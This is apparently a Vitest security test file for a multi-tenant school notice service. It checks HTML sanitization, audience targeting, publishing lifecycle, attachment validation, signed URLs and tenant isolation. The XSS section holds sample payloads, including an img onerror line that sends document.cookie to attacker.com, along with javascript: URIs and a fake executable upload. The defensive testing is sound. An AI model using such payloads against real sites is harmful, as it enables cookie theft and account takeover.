import { beforeEach, describe, expect, it, vi } from 'vitest';
import { BadRequestException, ForbiddenException, NotFoundException } from '@nestjs/common';
import type { AuthenticatedPrincipal } from '../../../core/tenancy/tenant-context.interface.js';
import { ConfigService } from '../../../core/config/config.service.js';
import { wrapSecret } from '../../../core/config/secret.js';
import { sanitizeNoticeBody } from '../utils/html-sanitizer.util.js';
import { NoticesService } from '../services/notices.service.js';
import { NoticeAttachmentsService } from '../services/notice-attachments.service.js';
import { NoticesController } from '../notices.controller.js';

describe('Notices Security Suite: XSS, Audience Targeting, Lifecycle, Attachments & Isolation', () => {
  const TENANT_A = '11111111-1111-1111-1111-111111111111';
  const TENANT_B = '22222222-2222-2222-2222-222222222222';

  const PRINCIPAL_USER = 'uuuu1111-1111-1111-1111-111111111111';
  const TEACHER_USER = 'uuuu2222-2222-2222-2222-222222222222';
  const STUDENT_USER_1 = 'uuuu3333-3333-3333-3333-333333333333';
  const STUDENT_USER_2 = 'uuuu4444-4444-4444-4444-444444444444';
  const GUARDIAN_USER = 'uuuu5555-5555-5555-5555-555555555555';

  const PRINCIPAL_ACTOR: AuthenticatedPrincipal = {
    userId: PRINCIPAL_USER,
    tenantId: TENANT_A,
    role: 'PRINCIPAL',
  };

  const TEACHER_ACTOR: AuthenticatedPrincipal = {
    userId: TEACHER_USER,
    tenantId: TENANT_A,
    role: 'TEACHER',
  };

  const STUDENT_1_ACTOR: AuthenticatedPrincipal = {
    userId: STUDENT_USER_1,
    tenantId: TENANT_A,
    role: 'STUDENT',
  };

  const STUDENT_2_ACTOR: AuthenticatedPrincipal = {
    userId: STUDENT_USER_2,
    tenantId: TENANT_A,
    role: 'STUDENT',
  };

  const GUARDIAN_ACTOR: AuthenticatedPrincipal = {
    userId: GUARDIAN_USER,
    tenantId: TENANT_A,
    role: 'GUARDIAN',
  };

  let mockTenantDb: any;
  let mockAuditService: any;
  let mockStudentsService: any;
  let mockGuardiansService: any;
  let mockNotificationsService: any;
  let mockConfigService: any;

  let noticesService: NoticesService;
  let attachmentsService: NoticeAttachmentsService;

  // In-memory mock DB stores
  let noticesDb: any[] = [];
  let versionsDb: any[] = [];
  let attachmentsDb: any[] = [];
  let receiptsDb: any[] = [];

  beforeEach(() => {
    noticesDb = [];
    versionsDb = [];
    attachmentsDb = [];
    receiptsDb = [];

    mockAuditService = {
      record: vi.fn().mockResolvedValue(undefined),
    };

    mockStudentsService = {
      getStudentByUserId: vi.fn().mockImplementation((tenantId: string, userId: string) => {
        if (userId === STUDENT_USER_1) {
          return Promise.resolve({
            id: 'student-record-1',
            tenantId,
            studentCode: 'S1',
            nameEn: 'Student One',
            nameBn: 'ছাত্র এক',
            gender: 'MALE',
            dateOfBirth: '2015-01-01',
            status: 'ACTIVE',
            currentLevelId: 'level-primary',
            currentSectionId: 'section-5a',
          });
        }
        if (userId === STUDENT_USER_2) {
          return Promise.resolve({
            id: 'student-record-2',
            tenantId,
            studentCode: 'S2',
            nameEn: 'Student Two',
            nameBn: 'ছাত্র দুই',
            gender: 'MALE',
            dateOfBirth: '2012-01-01',
            status: 'ACTIVE',
            currentLevelId: 'level-secondary',
            currentSectionId: 'section-9b',
          });
        }
        return Promise.resolve(null);
      }),
      getStudentById: vi.fn().mockImplementation((tenantId: string, studentId: string) => {
        if (studentId === 'student-record-1') {
          return Promise.resolve({
            id: 'student-record-1',
            tenantId,
            studentCode: 'S1',
            nameEn: 'Student One',
            nameBn: 'ছাত্র এক',
            gender: 'MALE',
            dateOfBirth: '2015-01-01',
            status: 'ACTIVE',
            currentLevelId: 'level-primary',
            currentSectionId: 'section-5a',
          });
        }
        return Promise.resolve(null);
      }),
    };

    mockGuardiansService = {
      getLinkedStudentIdsForGuardian: vi
        .fn()
        .mockImplementation((tenantId: string, guardianId: string) => {
          if (guardianId === GUARDIAN_USER) {
            return Promise.resolve(['student-record-1']);
          }
          return Promise.resolve([]);
        }),
    };

    mockNotificationsService = {
      estimateSmsCost: vi.fn().mockReturnValue({
        characterCount: 45,
        segmentCount: 1,
        costPerSegmentPoisha: 35,
        totalCostPoisha: 35,
        encoding: 'UCS2',
      }),
      getWalletSummary: vi.fn().mockResolvedValue({
        balancePoisha: 5000,
        currency: 'BDT',
      }),
    };

    const mockConfigMap: Record<string, any> = {
      jwtAccessSecret: wrapSecret('secret-for-notice-attachment-signing-32chars!'),
    };
    mockConfigService = {
      get: (k: string) => mockConfigMap[k] ?? null,
    } as unknown as ConfigService;

    const tx = {
      notice: {
        create: vi.fn().mockImplementation(({ data }) => {
          const row = {
            id: `notice-${noticesDb.length + 1}`,
            ...data,
            createdAt: new Date(),
            updatedAt: new Date(),
            deletedAt: null,
            publishedAt: data.publishedAt ?? (data.status === 'PUBLISHED' ? new Date() : null),
          };
          noticesDb.push(row);
          return row;
        }),
        update: vi.fn().mockImplementation(({ where, data }) => {
          const idx = noticesDb.findIndex(
            (n) => n.tenantId === where.tenantId_id.tenantId && n.id === where.tenantId_id.id,
          );
          if (idx === -1) throw new Error('Not found');
          noticesDb[idx] = { ...noticesDb[idx], ...data, updatedAt: new Date() };
          return noticesDb[idx];
        }),
        findUnique: vi.fn().mockImplementation(({ where }) => {
          const found = noticesDb.find(
            (n) => n.tenantId === where.tenantId_id.tenantId && n.id === where.tenantId_id.id,
          );
          return found || null;
        }),
        findMany: vi.fn().mockImplementation(({ where }) => {
          return noticesDb.filter((n) => {
            if (n.deletedAt !== null) return false;
            if (where.tenantId && n.tenantId !== where.tenantId) return false;
            if (where.status && n.status !== where.status) return false;
            if (where.isPublic !== undefined && n.isPublic !== where.isPublic) return false;
            if (where.publishedAt?.lte && n.publishedAt && n.publishedAt > where.publishedAt.lte)
              return false;
            return true;
          });
        }),
        count: vi.fn().mockImplementation(({ where }) => {
          return noticesDb.filter((n) => {
            if (n.deletedAt !== null) return false;
            if (where.tenantId && n.tenantId !== where.tenantId) return false;
            if (where.status && n.status !== where.status) return false;
            if (where.isPublic !== undefined && n.isPublic !== where.isPublic) return false;
            if (where.publishedAt?.lte && n.publishedAt && n.publishedAt > where.publishedAt.lte)
              return false;
            return true;
          }).length;
        }),
      },
      noticeVersion: {
        create: vi.fn().mockImplementation(({ data }) => {
          const row = { id: `version-${versionsDb.length + 1}`, ...data, createdAt: new Date() };
          versionsDb.push(row);
          return row;
        }),
        count: vi.fn().mockImplementation(({ where }) => {
          return versionsDb.filter(
            (v) => v.tenantId === where.tenantId && v.noticeId === where.noticeId,
          ).length;
        }),
        findMany: vi.fn().mockImplementation(({ where }) => {
          return versionsDb.filter(
            (v) => v.tenantId === where.tenantId && v.noticeId === where.noticeId,
          );
        }),
      },
      noticeAttachment: {
        create: vi.fn().mockImplementation(({ data }) => {
          const row = { id: `att-${attachmentsDb.length + 1}`, ...data, createdAt: new Date() };
          attachmentsDb.push(row);
          return row;
        }),
        findUnique: vi.fn().mockImplementation(({ where }) => {
          return (
            attachmentsDb.find(
              (a) => a.tenantId === where.tenantId_id.tenantId && a.id === where.tenantId_id.id,
            ) || null
          );
        }),
        findMany: vi.fn().mockImplementation(({ where }) => {
          return attachmentsDb.filter(
            (a) => a.tenantId === where.tenantId && a.noticeId === where.noticeId,
          );
        }),
        delete: vi.fn().mockImplementation(({ where }) => {
          const idx = attachmentsDb.findIndex(
            (a) => a.tenantId === where.tenantId_id.tenantId && a.id === where.tenantId_id.id,
          );
          if (idx !== -1) attachmentsDb.splice(idx, 1);
          return {};
        }),
      },
      noticeReadReceipt: {
        findUnique: vi.fn().mockImplementation(({ where }) => {
          const key = where.tenantId_noticeId_userId;
          return (
            receiptsDb.find(
              (r) =>
                r.tenantId === key.tenantId &&
                r.noticeId === key.noticeId &&
                r.userId === key.userId,
            ) || null
          );
        }),
        upsert: vi.fn().mockImplementation(({ create }) => {
          const existing = receiptsDb.find(
            (r) =>
              r.tenantId === create.tenantId &&
              r.noticeId === create.noticeId &&
              r.userId === create.userId,
          );
          if (existing) {
            existing.readAt = new Date();
            return existing;
          }
          const row = { id: `receipt-${receiptsDb.length + 1}`, ...create, readAt: new Date() };
          receiptsDb.push(row);
          return row;
        }),
        count: vi.fn().mockImplementation(({ where }) => {
          return receiptsDb.filter(
            (r) => r.tenantId === where.tenantId && r.noticeId === where.noticeId,
          ).length;
        }),
        findMany: vi.fn().mockImplementation(({ where }) => {
          return receiptsDb.filter(
            (r) => r.tenantId === where.tenantId && r.noticeId === where.noticeId,
          );
        }),
      },
    };

    mockTenantDb = {
      run: vi.fn().mockImplementation((tenantId: string, fn: (tx: any) => Promise<any>) => fn(tx)),
      tx,
    };

    attachmentsService = new NoticeAttachmentsService(
      mockTenantDb,
      mockAuditService,
      mockConfigService,
    );

    noticesService = new NoticesService(
      mockTenantDb,
      mockAuditService,
      attachmentsService,
      mockStudentsService,
      mockGuardiansService,
      mockNotificationsService,
    );
  });

  describe('1. Rich Text HTML Sanitization (XSS Defense)', () => {
    it('strips dangerous <script> tags and enclosed payload completely', () => {
      const malicious =
        '<p>সাধারণ নোটিশ</p><script>alert("XSS_ATTACK")</script><p>পরবর্তী অনুচ্ছেদ</p>';
      const sanitized = sanitizeNoticeBody(malicious);
      expect(sanitized).not.toContain('<script>');
      expect(sanitized).not.toContain('alert');
      expect(sanitized).toContain('<p>সাধারণ নোটিশ</p>');
      expect(sanitized).toContain('<p>পরবর্তী অনুচ্ছেদ</p>');
    });

    it('strips inline event handlers (onerror, onload, onclick, onmouseover)', () => {
      const malicious =
        '<img src="invalid.jpg" onerror="fetch(\'https://attacker.com/steal?\'+document.cookie)">';
      const sanitized = sanitizeNoticeBody(malicious);
      expect(sanitized).not.toContain('onerror');
      expect(sanitized).not.toContain('attacker.com');
    });

    it('neutralizes javascript: URIs in anchor tags while preserving safe links', () => {
      const malicious =
        '<a href="javascript:alert(document.cookie)">Click here for exam routine</a>';
      const sanitized = sanitizeNoticeBody(malicious);
      expect(sanitized).not.toContain('javascript:');
      expect(sanitized).not.toContain('alert');

      const safeLink = '<a href="https://example.com/routine.pdf">Download Routine</a>';
      const sanitizedSafe = sanitizeNoticeBody(safeLink);
      expect(sanitizedSafe).toContain('https://example.com/routine.pdf');
      expect(sanitizedSafe).toContain('rel="noopener noreferrer"');
    });

    it('rejects protocol-relative URLs (//) to prevent external phishing redirections', () => {
      const protocolRelative = '<a href="//evil-phishing.com/routine">Dangerous Link</a>';
      const sanitized = sanitizeNoticeBody(protocolRelative);
      expect(sanitized).not.toContain('//evil-phishing.com');
      expect(sanitized).not.toContain('<a href');
    });

    it('preserves rich Bangla and Arabic Unicode text and safe formatting tags', () => {
      const richContent =
        '<h1>জরুরি বিজ্ঞপ্তি</h1><p>সকল <strong>শিক্ষার্থী</strong> ও অভিভাবকদের জানানো যাচ্ছে।</p><blockquote>مرحبا بكم</blockquote>';
      const sanitized = sanitizeNoticeBody(richContent);
      expect(sanitized).toContain('<h1>জরুরি বিজ্ঞপ্তি</h1>');
      expect(sanitized).toContain('<strong>শিক্ষার্থী</strong>');
      expect(sanitized).toContain('<blockquote>مرحبا بكم</blockquote>');
    });
  });

  describe('2. Audience Targeting Scoping & Leak Prevention', () => {
    it('allows targeted roles (e.g. TEACHER) and blocks out-of-scope roles (e.g. STUDENT)', async () => {
      const created = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Teachers Staff Meeting Notice',
          body: 'Meeting in conference room at 3 PM',
          targetType: 'ROLE',
          targetRoles: ['TEACHER'],
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      // 1. Teacher can access
      const teacherView = await noticesService.getNoticeById(TENANT_A, created.id, TEACHER_ACTOR);
      expect(teacherView.id).toBe(created.id);

      // 2. Student cannot access (ForbiddenException)
      await expect(
        noticesService.getNoticeById(TENANT_A, created.id, STUDENT_1_ACTOR),
      ).rejects.toThrow(ForbiddenException);

      // 3. In list, student does not see the notice
      const studentList = await noticesService.listNotices(TENANT_A, {}, STUDENT_1_ACTOR);
      expect(studentList.data.find((n) => n.id === created.id)).toBeUndefined();
    });

    it('allows targeted INDIVIDUAL users and blocks other individuals', async () => {
      const created = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Special Scholarship Notice for Student 1',
          body: 'Please collect your grant from office.',
          targetType: 'INDIVIDUAL',
          targetUserIds: [STUDENT_USER_1],
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      // Student 1 can view
      const s1View = await noticesService.getNoticeById(TENANT_A, created.id, STUDENT_1_ACTOR);
      expect(s1View.id).toBe(created.id);

      // Student 2 is blocked
      await expect(
        noticesService.getNoticeById(TENANT_A, created.id, STUDENT_2_ACTOR),
      ).rejects.toThrow(ForbiddenException);
    });

    it('allows LEVEL targeting to matched student & guardian and blocks non-matching level', async () => {
      const created = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Primary Section Sports Day',
          body: 'All primary students attend on Sunday.',
          targetType: 'LEVEL',
          targetLevelIds: ['level-primary'],
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      // Student 1 is in level-primary -> Allowed
      const s1 = await noticesService.getNoticeById(TENANT_A, created.id, STUDENT_1_ACTOR);
      expect(s1.id).toBe(created.id);

      // Guardian has a child in level-primary -> Allowed
      const g = await noticesService.getNoticeById(TENANT_A, created.id, GUARDIAN_ACTOR);
      expect(g.id).toBe(created.id);

      // Student 2 is in level-secondary -> Blocked
      await expect(
        noticesService.getNoticeById(TENANT_A, created.id, STUDENT_2_ACTOR),
      ).rejects.toThrow(ForbiddenException);
    });

    it('allows privileged managers (PRINCIPAL) to view notices across all audience targets', async () => {
      const created = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Confidential Teacher Note',
          body: 'For teachers only',
          targetType: 'ROLE',
          targetRoles: ['TEACHER'],
          publishNow: true,
        },
        TEACHER_ACTOR,
      );

      const principalView = await noticesService.getNoticeById(
        TENANT_A,
        created.id,
        PRINCIPAL_ACTOR,
      );
      expect(principalView.id).toBe(created.id);
    });
  });

  describe('3. Scheduled Publishing and Expiration Logic', () => {
    it('hides scheduled future notices from regular viewers until publish date arrives', async () => {
      const futureDate = new Date(Date.now() + 86400000); // +1 day
      const scheduled = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Advance Notice for Next Week',
          body: 'Not yet visible to students',
          targetType: 'ALL',
          publishedAt: futureDate.toISOString(),
        },
        PRINCIPAL_ACTOR,
      );

      // Student cannot view early (ForbiddenException)
      await expect(
        noticesService.getNoticeById(TENANT_A, scheduled.id, STUDENT_1_ACTOR),
      ).rejects.toThrow(ForbiddenException);

      // Excluded from student notice list
      const list = await noticesService.listNotices(TENANT_A, {}, STUDENT_1_ACTOR);
      expect(list.data.find((n) => n.id === scheduled.id)).toBeUndefined();

      // Author/Manager CAN view their scheduled notices
      const authorView = await noticesService.getNoticeById(
        TENANT_A,
        scheduled.id,
        PRINCIPAL_ACTOR,
      );
      expect(authorView.id).toBe(scheduled.id);
    });

    it('hides expired notices from regular viewers while visible to admins', async () => {
      const pastDate = new Date(Date.now() - 10000); // 10 seconds ago
      const created = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Flash Poll Announcement',
          body: 'Expires quickly',
          targetType: 'ALL',
          expiresAt: pastDate.toISOString(),
        },
        PRINCIPAL_ACTOR,
      );

      // Student cannot view expired notice (NotFoundException)
      await expect(
        noticesService.getNoticeById(TENANT_A, created.id, STUDENT_1_ACTOR),
      ).rejects.toThrow(NotFoundException);

      // Manager can inspect expired notice
      const mgrView = await noticesService.getNoticeById(TENANT_A, created.id, PRINCIPAL_ACTOR);
      expect(mgrView.id).toBe(created.id);
    });
  });

  describe('4. Public Notice Board (Zero-Auth Endpoint)', () => {
    it('returns ONLY published, non-expired notices explicitly marked isPublic: true', async () => {
      // 1. Public notice
      const publicNotice = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Admission Open 2026',
          body: 'Admissions open for Play to Class 9.',
          targetType: 'ALL',
          isPublic: true,
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      // 2. Internal notice (isPublic: false)
      await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Internal Staff Circular',
          body: 'Confidential staff matters.',
          targetType: 'ALL',
          isPublic: false,
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      // 3. Public but draft notice
      await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Draft Public Press Release',
          body: 'Not yet approved or published.',
          targetType: 'ALL',
          isPublic: true,
          publishNow: false,
        },
        PRINCIPAL_ACTOR,
      );

      const publicList = await noticesService.listPublicNotices(TENANT_A);
      expect(publicList.data.length).toBe(1);
      expect(publicList.data[0]?.id).toBe(publicNotice.id);
      expect(publicList.data[0]?.title).toBe('Admission Open 2026');

      // Individual public get
      const item = await noticesService.getPublicNoticeById(TENANT_A, publicNotice.id);
      expect(item.id).toBe(publicNotice.id);
    });

    it('blocks direct public access to internal or unapproved notices', async () => {
      const internal = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Internal Memo',
          body: 'Not public',
          targetType: 'ALL',
          isPublic: false,
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      await expect(noticesService.getPublicNoticeById(TENANT_A, internal.id)).rejects.toThrow(
        NotFoundException,
      );
    });
  });

  describe('5. Post-Publishing Versioning & Audit History', () => {
    it('creates an immutable NoticeVersion snapshot when a published notice is updated', async () => {
      const notice = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Annual Sports Schedule Initial',
          body: 'Events start at 9:00 AM.',
          targetType: 'ALL',
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      expect(versionsDb.length).toBe(0);

      // Update the published notice content
      await noticesService.updateNotice(
        TENANT_A,
        notice.id,
        {
          title: 'Annual Sports Schedule Revised',
          body: 'Events start at 10:00 AM due to fog.',
          changeSummary: 'Updated time from 9 AM to 10 AM',
        },
        PRINCIPAL_ACTOR,
      );

      // Version created
      expect(versionsDb.length).toBe(1);
      expect(versionsDb[0].versionNumber).toBe(1);
      expect(versionsDb[0].title).toBe('Annual Sports Schedule Initial');
      expect(versionsDb[0].body).toBe('Events start at 9:00 AM.');
      expect(versionsDb[0].changeSummary).toBe('Updated time from 9 AM to 10 AM');

      // Audit recorded
      expect(mockAuditService.record).toHaveBeenCalledWith(
        expect.anything(),
        expect.objectContaining({
          action: 'UPDATE',
          entityType: 'Notice',
        }),
      );
    });
  });

  describe('6. Read Receipts Tracking & Privacy', () => {
    it('records read receipt when user opens notice requiring receipt, and restricts receipt reporting to author/manager', async () => {
      const notice = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Mandatory Policy Acknowledgement',
          body: 'Please read carefully.',
          targetType: 'ALL',
          trackReadReceipts: true,
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      // Student 1 views the notice
      await noticesService.getNoticeById(TENANT_A, notice.id, STUDENT_1_ACTOR);

      // Read receipt was recorded
      expect(receiptsDb.length).toBe(1);
      expect(receiptsDb[0].userId).toBe(STUDENT_USER_1);

      // Principal can view read receipts report
      const report = await noticesService.listReadReceipts(TENANT_A, notice.id, PRINCIPAL_ACTOR);
      expect(report.total).toBe(1);

      // Regular student cannot view other users read receipts (ForbiddenException)
      await expect(
        noticesService.listReadReceipts(TENANT_A, notice.id, STUDENT_2_ACTOR),
      ).rejects.toThrow(ForbiddenException);
    });
  });

  describe('7. Attachment Security & Signed URLs', () => {
    it('rejects oversized files exceeding 10MB ceiling', async () => {
      const notice = await noticesService.createNotice(
        TENANT_A,
        { title: 'Doc Notice', body: 'Test', targetType: 'ALL', publishNow: true },
        PRINCIPAL_ACTOR,
      );

      const oversizedBytes = 11 * 1024 * 1024; // 11MB
      await expect(
        attachmentsService.uploadAttachment(
          TENANT_A,
          notice.id,
          {
            fileName: 'huge.pdf',
            mimeType: 'application/pdf',
            base64Payload: 'JVBERi0xLjQ=',
            fileSizeBytes: oversizedBytes,
          },
          PRINCIPAL_ACTOR,
        ),
      ).rejects.toThrow(BadRequestException);
    });

    it('rejects forbidden file extensions or invalid magic bytes (e.g. .exe masquerading as .pdf)', async () => {
      const notice = await noticesService.createNotice(
        TENANT_A,
        { title: 'Doc Notice', body: 'Test', targetType: 'ALL', publishNow: true },
        PRINCIPAL_ACTOR,
      );

      // DOS/PE executable magic header 'MZ' (4D 5A)
      const mzBase64 = Buffer.from('MZ\x90\x00\x03\x00\x00\x00').toString('base64');

      await expect(
        attachmentsService.uploadAttachment(
          TENANT_A,
          notice.id,
          {
            fileName: 'malware.exe',
            mimeType: 'application/octet-stream',
            base64Payload: mzBase64,
            fileSizeBytes: 1024,
          },
          PRINCIPAL_ACTOR,
        ),
      ).rejects.toThrow(BadRequestException);
    });

    it('generates HMAC-signed short-lived URL and rejects tampered or expired signature', async () => {
      const notice = await noticesService.createNotice(
        TENANT_A,
        { title: 'Doc Notice', body: 'Test', targetType: 'ALL', publishNow: true },
        PRINCIPAL_ACTOR,
      );

      // Valid PDF magic header '%PDF-'
      const validPdfBase64 = Buffer.from('%PDF-1.5 test content').toString('base64');
      const attachment = await attachmentsService.uploadAttachment(
        TENANT_A,
        notice.id,
        {
          fileName: 'syllabus.pdf',
          mimeType: 'application/pdf',
          base64Payload: validPdfBase64,
          fileSizeBytes: 200,
        },
        PRINCIPAL_ACTOR,
      );

      // 1. Generate valid download URL
      const signedUrl = attachmentsService.generateSignedAttachmentUrl(
        TENANT_A,
        attachment.id,
        900,
      );
      expect(signedUrl).toContain('/download?exp=');
      expect(signedUrl).toContain('&sig=');

      const url = new URL(`http://localhost${signedUrl}`);
      const exp = url.searchParams.get('exp')!;
      const sig = url.searchParams.get('sig')!;

      // 2. Valid signature verification succeeds
      const stream = await attachmentsService.streamAttachment(TENANT_A, attachment.id, exp, sig);
      expect(stream.fileName).toBe('syllabus.pdf');

      // 3. Tampered signature rejected
      await expect(
        attachmentsService.streamAttachment(
          TENANT_A,
          attachment.id,
          exp,
          'tampered-sig-1234567890abcdef',
        ),
      ).rejects.toThrow(ForbiddenException);

      // 4. Expired signature rejected
      await expect(
        attachmentsService.streamAttachment(
          TENANT_A,
          attachment.id,
          String(Math.floor(Date.now() / 1000) - 60), // expired 1 min ago
          sig,
        ),
      ).rejects.toThrow(ForbiddenException);
    });
  });

  describe('8. Strict Multi-Tenant Isolation', () => {
    it('prevents tenant B from reading or modifying notices belonging to tenant A', async () => {
      const noticeA = await noticesService.createNotice(
        TENANT_A,
        {
          title: 'Tenant A Secret Notice',
          body: 'Tenant A private data',
          targetType: 'ALL',
          publishNow: true,
        },
        PRINCIPAL_ACTOR,
      );

      const userTenantB: AuthenticatedPrincipal = {
        userId: 'user-b',
        tenantId: TENANT_B,
        role: 'PRINCIPAL',
      };

      // Tenant B cannot fetch notice from Tenant A
      await expect(noticesService.getNoticeById(TENANT_B, noticeA.id, userTenantB)).rejects.toThrow(
        NotFoundException,
      );

      // Tenant B cannot update notice from Tenant A
      await expect(
        noticesService.updateNotice(
          TENANT_B,
          noticeA.id,
          { title: 'Hacked by Tenant B' },
          userTenantB,
        ),
      ).rejects.toThrow(NotFoundException);
    });
  });

  describe('9. Public Notices Controller Tenant Identification Enforcement (Red Team Finding 2)', () => {
    it('rejects public notice listing when tenant identifier is missing', async () => {
      const controller = new NoticesController(noticesService, attachmentsService);

      await expect(
        controller.listPublicNotices(undefined as any, undefined as any, {} as any),
      ).rejects.toThrow(BadRequestException);

      await expect(controller.listPublicNotices('', '', {} as any)).rejects.toThrow(
        /Tenant identification/,
      );
    });

    it('rejects public notice getById when tenant identifier is missing', async () => {
      const controller = new NoticesController(noticesService, attachmentsService);

      await expect(
        controller.getPublicNoticeById('some-notice-id', undefined as any, undefined as any),
      ).rejects.toThrow(BadRequestException);
    });

    it('rejects public attachment download when tenant identifier is missing', async () => {
      const controller = new NoticesController(noticesService, attachmentsService);

      const res = { setHeader: vi.fn(), send: vi.fn() } as any;

      await expect(
        controller.downloadAttachment(
          'some-attachment-id',
          undefined as any,
          undefined as any,
          '1234567890',
          'signature',
          res,
        ),
      ).rejects.toThrow(BadRequestException);
    });
  });
});
